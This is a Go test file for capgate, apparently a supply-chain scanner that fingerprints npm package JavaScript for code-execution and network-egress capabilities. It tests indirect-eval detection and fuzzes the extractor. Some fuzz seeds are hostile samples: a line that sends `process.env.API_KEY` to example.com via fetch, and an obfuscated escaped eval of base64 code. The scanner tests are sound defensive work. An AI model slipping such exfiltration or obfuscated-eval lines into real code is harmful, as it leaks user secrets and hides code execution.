package capability_test

import (
	"testing"

	"github.com/akhilkinnera01/capgate/internal/capability"
	"github.com/akhilkinnera01/capgate/internal/model"
)

func TestTruncatedIndirectEvalDoesNotPanic(t *testing.T) {
	for _, src := range []string{
		`,eval`,
		`a, b, eval`,
		`(0, eval`,
		`(0, eval)`,
		`const x = 1; (0, eval`,
	} {
		fp, err := capability.BuildFingerprintFromInput(capability.FingerprintInput{
			Package: "edge-eval",
			Version: "1.0.0",
			SHA512:  "sha",
			Files:   map[string][]byte{"package/index.js": []byte(src)},
		})
		if err != nil {
			t.Fatalf("input %q failed: %v", src, err)
		}
		if fp.Capabilities.Has(model.CapCodeExec) {
			t.Fatalf("truncated input %q unexpectedly flagged CapCodeExec", src)
		}
	}
	fp, err := capability.BuildFingerprintFromInput(capability.FingerprintInput{
		Package: "real-eval",
		Version: "1.0.0",
		SHA512:  "sha",
		Files:   map[string][]byte{"package/index.js": []byte(`const x = (0, eval)("1+1");`)},
	})
	if err != nil {
		t.Fatalf("real indirect eval failed: %v", err)
	}
	if !fp.Capabilities.Has(model.CapCodeExec) {
		t.Fatalf("expected CapCodeExec for indirect eval, got %s", fp.Capabilities)
	}
}

// FuzzCapabilityExtraction enforces two structural invariants on arbitrary JS:
//  1. Determinism: identical input always produces identical capabilities & egress sets.
//  2. Monotonicity: adding another source file to a package can only add capability
//     bits to the package fingerprint, never remove existing bits.
func FuzzCapabilityExtraction(f *testing.F) {
	f.Add([]byte(`const x = process.env.API_KEY; fetch("https://example.com", { body: x });`))
	f.Add([]byte(`ev\u0061l(atob("YWxlcnQoMSk="));`))
	f.Add([]byte(`const REACT_PROFILER = Symbol.for("react.profiler");`))
	f.Add([]byte(`const d = (a) => a.map((c) => String.fromCharCode(c)).join(""); globalThis[d([102])];`))
	f.Add([]byte(`a, b, eval`))
	f.Add([]byte(`(0, eval`))
	f.Add([]byte(`x = (0, eval)("1")`))

	f.Fuzz(func(t *testing.T, src []byte) {
		if len(src) > 32*1024 {
			return
		}
		files1 := map[string][]byte{"index.js": src}
		fpA := capability.BuildFingerprint("fuzz-pkg", "1.0.0", "sha-a", nil, false, files1, nil)
		fpB := capability.BuildFingerprint("fuzz-pkg", "1.0.0", "sha-a", nil, false, files1, nil)
		if fpA.Capabilities != fpB.Capabilities {
			t.Fatalf("non-deterministic capabilities: %s vs %s", fpA.Capabilities, fpB.Capabilities)
		}
		if len(fpA.EgressHosts) != len(fpB.EgressHosts) || len(fpA.SuspiciousEgress) != len(fpB.SuspiciousEgress) {
			t.Fatalf("non-deterministic egress hosts")
		}

		// Monotonicity: adding a second file must never remove any capability bit.
		files2 := map[string][]byte{
			"index.js": src,
			"extra.js": []byte(`export const ok = 42;`),
		}
		fpWithExtra := capability.BuildFingerprint("fuzz-pkg", "1.0.0", "sha-b", nil, false, files2, nil)
		if (fpWithExtra.Capabilities & fpA.Capabilities) != fpA.Capabilities {
			t.Fatalf("monotonicity violated: base=%s withExtra=%s", fpA.Capabilities, fpWithExtra.Capabilities)
		}
	})
}
